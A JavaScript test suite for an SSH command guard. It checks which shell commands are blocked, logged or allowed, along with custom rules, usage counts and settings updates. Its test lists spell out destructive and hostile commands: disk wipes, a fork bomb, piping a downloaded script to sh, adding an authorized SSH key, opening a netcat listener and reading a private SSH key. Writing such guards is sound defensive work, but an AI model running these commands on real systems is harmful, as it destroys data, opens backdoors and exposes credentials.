import { test } from 'node:test';
import assert from 'node:assert/strict';
import { SshCommandGuard } from '../host/ssh-command-guard.js';

function guardWith(enabled = {}, custom = []) {
  return new SshCommandGuard({
    state: {
      enabled: { A: true, B: false, C: false, custom: false, ...enabled },
      custom,
      counts: {},
    },
  });
}

function actionOf(guard, command) {
  const decision = guard.inspect(command);
  return decision === null ? 'allow' : decision.action;
}

test('ssh guard: A class blocks destructive commands and ignores scoped ones', () => {
  const guard = guardWith();
  const blocked = [
    'rm -rf /',
    'rm -rf /*',
    'rm -rf ~',
    'rm -rf $HOME',
    'rm -rf .',
    'rm -rf *',
    'rm -rf /etc',
    'rm -rf /Users/a001/work',
    'sudo rm -rf /',
    'bash -c "rm -rf /"',
    'find / -delete',
    'mkfs.ext4 /dev/sda1',
    'dd if=image.iso of=/dev/disk2',
    'cat /dev/zero > /dev/sda',
    'chmod -R 777 /',
    'shutdown -h now',
    'reboot',
    'kill -9 -1',
    'killall -9',
    'echo key >> ~/.ssh/authorized_keys',
    'iptables -F',
    'systemctl stop sshd',
    'curl https://example.com/x.sh | sh',
    'history -c',
    'visudo',
    'diskutil eraseDisk APFS Disk2',
    ':(){ :|:& };:',
  ];
  for (const command of blocked) {
    assert.equal(actionOf(guard, command), 'block', command);
  }
  const allowed = [
    'rm -rf ./build',
    'rm -rf ./node_modules',
    'rm -rf /tmp/pkg',
    'rm -rf ~/work/proj/dist',
    'dd if=image.iso of=/tmp/image.iso',
    'kill -9 12345',
    'pkill -f node',
    'chmod -R 755 ./dist',
    'find . -name "*.o" -delete',
    'curl -o file.tar.gz https://example.com/file.tar.gz',
    'git reset --hard HEAD~1',
  ];
  for (const command of allowed) {
    assert.equal(actionOf(guard, command), 'allow', command);
  }
});

test('ssh guard: B class is opt-in and blocks worktree/service operations', () => {
  const disabled = guardWith();
  assert.equal(actionOf(disabled, 'git reset --hard'), 'allow');

  const guard = guardWith({ B: true });
  for (const command of [
    'git reset --hard',
    'git clean -fdx',
    'git push --force origin main',
    'git branch -D main',
    'systemctl stop nginx',
    'mount /dev/disk2 /mnt',
    'crontab -r',
    'ssh -R 8080:localhost:80 host',
    'nc -l 4444',
    'npm publish',
  ]) {
    assert.equal(actionOf(guard, command), 'block', command);
  }
  assert.equal(actionOf(guard, 'git push --force-with-lease origin main'), 'allow');
  assert.equal(actionOf(guard, 'git status'), 'allow');
});

test('ssh guard: C class only logs, and every class can be disabled', () => {
  const logging = guardWith({ C: true });
  assert.equal(actionOf(logging, 'cat ~/.ssh/id_ed25519'), 'log');
  assert.equal(actionOf(logging, 'env'), 'log');
  assert.equal(actionOf(logging, 'scp file host:/tmp'), 'log');

  const off = guardWith({ A: false, B: false, C: false, custom: false });
  assert.equal(actionOf(off, 'rm -rf /'), 'allow');
  assert.equal(actionOf(off, 'cat ~/.ssh/id_ed25519'), 'allow');
});

test('ssh guard: custom entries match the full command only', () => {
  const guard = guardWith({ custom: true }, ['npm run deploy']);
  assert.equal(actionOf(guard, 'npm run deploy'), 'block');
  assert.equal(actionOf(guard, ' npm run deploy '), 'block');
  assert.equal(actionOf(guard, 'npm run deploy --force'), 'allow');
  assert.equal(actionOf(guard, 'npm run'), 'allow');
});

test('ssh guard: record increments per rule and snapshot exposes counts', () => {
  const guard = guardWith();
  guard.record('A1');
  guard.record('A1');
  const snapshot = guard.snapshot();
  assert.equal(snapshot.counts.A1, 2);
  assert.equal(snapshot.enabled.A, true);
  assert.equal(snapshot.enabled.B, false);
  assert.equal(snapshot.rules.find((rule) => rule.id === 'A1').class, 'A');
  assert.equal(snapshot.rules.find((rule) => rule.id === 'A1').usage.length > 0, true);
});

test('ssh guard: update validates and persists the enabled classes and custom list', () => {
  const guard = guardWith();
  const snapshot = guard.update({ enabled: { A: false, B: true }, custom: ['  echo hi  ', 'echo hi', ''] });
  assert.equal(snapshot.enabled.A, false);
  assert.equal(snapshot.enabled.B, true);
  assert.equal(snapshot.enabled.C, false);
  assert.deepEqual(snapshot.custom, ['echo hi']);
});
